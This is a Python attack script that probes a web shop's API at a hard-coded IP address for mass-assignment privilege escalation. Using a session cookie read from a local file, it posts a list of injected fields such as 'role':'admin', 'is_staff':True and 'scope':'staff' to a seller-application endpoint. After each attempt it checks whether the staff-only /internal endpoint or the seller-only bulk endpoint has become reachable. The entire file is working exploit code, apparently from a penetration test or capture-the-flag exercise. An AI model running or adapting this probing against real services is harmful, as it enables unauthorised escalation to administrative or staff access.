import json, urllib.request, urllib.error
B="http://20.207.193.56:8800"
UA="Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/152.0.0.0 Safari/537.36"
lsid=[l.split('\t')[-1].strip() for l in open('/tmp/lum3.txt') if 'lsid' in l][0]
CK='lsid='+lsid
def post(path, payload):
    r=urllib.request.Request(B+path, data=json.dumps(payload).encode(), headers={'Content-Type':'application/json','User-Agent':UA,'Cookie':CK})
    try:
        with urllib.request.urlopen(r, timeout=20) as resp: return resp.status, resp.read().decode()
    except urllib.error.HTTPError as e: return e.code, e.read().decode()
def get(path):
    r=urllib.request.Request(B+path, headers={'User-Agent':UA,'Cookie':CK})
    try:
        with urllib.request.urlopen(r, timeout=20) as resp: return resp.status, resp.read().decode()
    except urllib.error.HTTPError as e: return e.code, e.read().decode()
cases=[
 ("scope_staff", {"scope":"staff"}), ("scope_seller", {"scope":"seller"}),
 ("role_staff", {"role":"staff"}), ("role_admin", {"role":"admin"}),
 ("is_staff", {"is_staff":True}), ("is_admin", {"is_admin":True}),
 ("staff", {"staff":True}), ("admin", {"admin":True}), ("seller", {"seller":True}), ("is_seller", {"is_seller":True}),
 ("roles_staff", {"roles":["staff"]}), ("scopes_staff", {"scopes":["staff"]}), ("permissions_staff", {"permissions":["staff"]}),
 ("activated", {"activated":True}), ("seller_activated", {"seller_activated":True}), ("is_activated_seller", {"is_activated_seller":True}),
 ("status_approved", {"status":"approved"}), ("status_active", {"status":"active"}),
 ("seller_obj", {"seller":{"activated":True,"scope":"seller"}}),
 ("application_obj", {"application":{"status":"approved"}}),
 ("verification_obj", {"verification":{"status":"approved"}}),
]
for name, extra in cases:
    prof={"description":"Authentic spices"}; prof.update(extra)
    st,body=post('/api/seller/apply', {"store":"SpiceRoute","profile":prof})
    code,ib=get('/internal'); sc,bb=post('/api/seller/bulk', {"manifest":"{}","sig":"x"})
    print(name, '| apply:',body[:90], '| internal staff-open:', 'Staff scope required' not in ib, '| bulk seller-open:', 'seller scope required' not in bb, flush=True)
    if 'Staff scope required' not in ib or 'seller scope required' not in bb:
        print('!!! CHANGE'); break
print('done')
